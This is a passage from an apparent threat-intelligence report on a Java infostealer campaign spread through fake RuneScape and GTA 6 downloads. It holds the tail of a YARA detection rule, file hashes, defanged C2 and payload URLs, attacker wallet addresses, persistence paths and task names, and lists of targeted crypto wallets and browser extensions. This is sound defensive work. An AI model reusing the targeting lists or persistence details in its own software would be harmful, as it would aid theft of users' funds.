        $c_exfil = "Main$Exfil.class" ascii
        $c_runelite = "Main$RuneLite.class" ascii
        $c_persist = "Main$Persist.class" ascii
        $c_wallets = "Main$Wallets.class" ascii
        $c_filecollector = "Main$FileCollector.class" ascii
    condition:
        uint32(0) == 0x04034B50 and
        filesize > 2MB and filesize < 20MB and
        4 of ($c_*)
}
```

## IoCs

SHA-256

4f01d9e27ee8f71c2cfd871beb668238d3fb62b69178c91aa9791f9ab188de5c

**RuneWild.jar** · XOR `0x34`, signed (`CN=RuneWild`), URL-scrubbed

Observed · Dec 2, 2026, 8:29:00 PM UTC

SHA-256

da8dbaff6707243d6771d6cc2d3b205f8cfe4d8f13fd433dceeb4add48263f29

**Ikov.jar** · XOR `0x34`, unsigned, C2 `tribot[.]co[.]uk`

Observed · Dec 2, 2026, 8:29:00 PM UTC

SHA-256

465679e6681b6a710da93b28792c11dc434908449ea5da99e519680accee8ec8

**RuneWild.jar** · XOR `0x01`, signed (`CN=RuneWild`), URL-scrubbed

Observed · Dec 2, 2026, 5:29:00 PM UTC

SHA-256

1d998256b8179692151677a847a645f6abaeac38e3f1453731a1ba4c5a29574f

**Ikov.jar** · No inner XOR; C2 `gta6pcedition[.]com`

Observed · Dec 1, 2026, 4:32:00 AM UTC

SHA-256

dc00a320f9c3e1470d1f6f6ec6253701f71609962d82490efceb892deec603d6

**GTA6.jar** · Earlier build (no inner XOR)

Observed · Nov 30, 2026, 6:57:00 AM UTC

SHA-256

4d403b3aa31dc391121ded10201bce6a45ab75f7d85e86b2465afa68e3698e4d

**Tribot.jar** · Earlier build (no inner XOR, 2-line VBS)

Observed · Nov 30, 2026, 6:57:00 AM UTC

SHA-256

62f6920d93bb1dc803897687a76ae666bf2816f390253a0dfac20b65169f44e1

**RuneWild.jar** · Earlier build (no inner XOR)

Observed · Nov 29, 2026, 2:10:00 AM UTC

Note: further samples can be found in [this VirusTotal collection](https://www.virustotal.com/gui/collection/2b62b0a72b1fb7c609bca0950cf92328030bbd9899036d2ede360f6c1f9ed13c/iocs), and on [MalwareBazaar](https://bazaar.abuse.ch/) under the tag `runelure`.

SHA-256

1680154a48fd76abbfc256b8e4bfc2f18188aef651e9ba6737884ef75c4a1b39

**abe.exe** · UPX-packed ChromElevator

SHA-256

b672e4feccb405ba428f7cf7805245e897c9ea7b313e951b54341c8819e1bfcb

**RuneLite.exe** · Launch4j trojanized RuneLite client

Cert SHA-256

9B:83:85:55:EA:6F:B0:37:4F:B5:5E:E8:8E:20:1D:B2:30:BF:C6:B7:F0:FB:7F:F5:AD:32:4B:B8:DC:AE:23:89

**CN=RuneWild** · Self-signed keystore; serial 093DB5882FDDE90B

URL

RuneWild hxxps://runewild\[.\]org/downloads/RuneWild.jar

Ikov hxxps://ikovrsps\[.\]com/Ikov.jar

TRiBot hxxps://tribot\[.\]co\[.\]uk/Tribot.jar

GTA 6 hxxps://gta6pcedition\[.\]com/GTA6.jar

**Payload delivery**

URL

RuneWild hxxps://runewild\[.\]org/gamefilesnew/gateway.php

Ikov / TRiBot hxxps://tribot\[.\]co\[.\]uk/gateway.php

GTA 6 / Ikov hxxps://gta6pcedition\[.\]com/gateway.php

**C2 gateway**

URL

RuneWild hxxps://runewild\[.\]org/gamefilesnew/RuneLite.exe

Ikov / TRiBot / GTA 6 hxxps://runeliteplus\[.\]net/downloads/RuneLite.exe

**Trojanized RuneLite**

URL

RuneWild hxxps://api-runelite\[.\]net/scrilla/bootstrap.php

Ikov / TRiBot / GTA 6 hxxps://api-runelite\[.\]net/bootstrap.php

**Stage 3 bootstrap**

URL

RuneWild hxxps://runewild\[.\]org/gamefilesnew/abe.exe

Ikov / TRiBot hxxps://tribot\[.\]co\[.\]uk/abe.exe

GTA 6 / Ikov hxxps://gta6pcedition\[.\]com/abe.exe

**ABE helper**

EVM

0x24f986fb40B95125f67527B4a1D7f1b1EacEa05c

BTC

bc1qpuyk33zygw35jsy75gdvxamq87cazxc4dy2f6h

SOL

E9wTYd7cUid8GbQeNQu14JLeZzf5qnfgYKqKNy7P1pZK

TRX

TCCt6zYzrYnbbB4cypEPDf7KF1fdyYDCNW

LTC

ltc1qfvgkf4tuy4e0xgmc0tjj5t4mvux3khkw9vslxf

XRP

r92C9W3Z9z1kcuh91DCabRkP2QTCycogRo

DOGE

DJbAHA82xeg969HopSoXJ8shzasNKCDsa4

File path

%LOCALAPPDATA%\\JagexLauncher\\JagexLauncher.jar

Persisted JAR copy

File path

%LOCALAPPDATA%\\RuneLite\\RuneLite.exe.bak-<epoch>

Backup of legitimate RuneLite binary after replacement

File path

%TEMP%\\.rlbeat

Beacon heartbeat mutex file

File path

Initial run %TEMP%\\.jc

Beacon mode %TEMP%\\.jb

**Staging directories**

File path

%TEMP%\\Microsoft.Update.<rand>.exe

Downloaded ChromElevator helper

Registry key

HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\JagexLauncher

Sched. task

Logon JagexLauncherUpdate

20-min watchdog JagexLauncherWatch

**Scheduled tasks**

1.  **RuneLite** is a popular legitimate Old School RuneScape (OSRS) client. [↩](#fnref:1 "return to article")
    
2.  **Desktop wallet paths:** Exodus (`exodus.wallet` and `exodus.wallet.exodus`), Electrum, ElectrumLTC, Atomic, Coinomi, Bitcoin Core, Ethereum keystore, Monero, Monero GUI, MyMonero, TrustWallet, Guarda, TokenPocket, Cardano Daedalus, Yoroi Desktop, Nault, Wasabi, Feather, and Binance Desktop. [↩](#fnref:2 "return to article")
    
3.  **Chromium wallet extensions:** MetaMask, Rabby, Coinbase, Trust, TronLink, Binance, OKX, Bitget, 1inch, Zerion, Enkrypt, BlockWallet, Coin98, MathWallet, Core, Phantom, Solflare, Slope, Backpack, ExodusWeb, XDEFI, Leather, MagicEden, Keplr, Temple, Polkadot.js, Talisman, Nami, Eternl, Yoroi, Suiet, and SuiWallet. [↩](#fnref:3 "return to article")
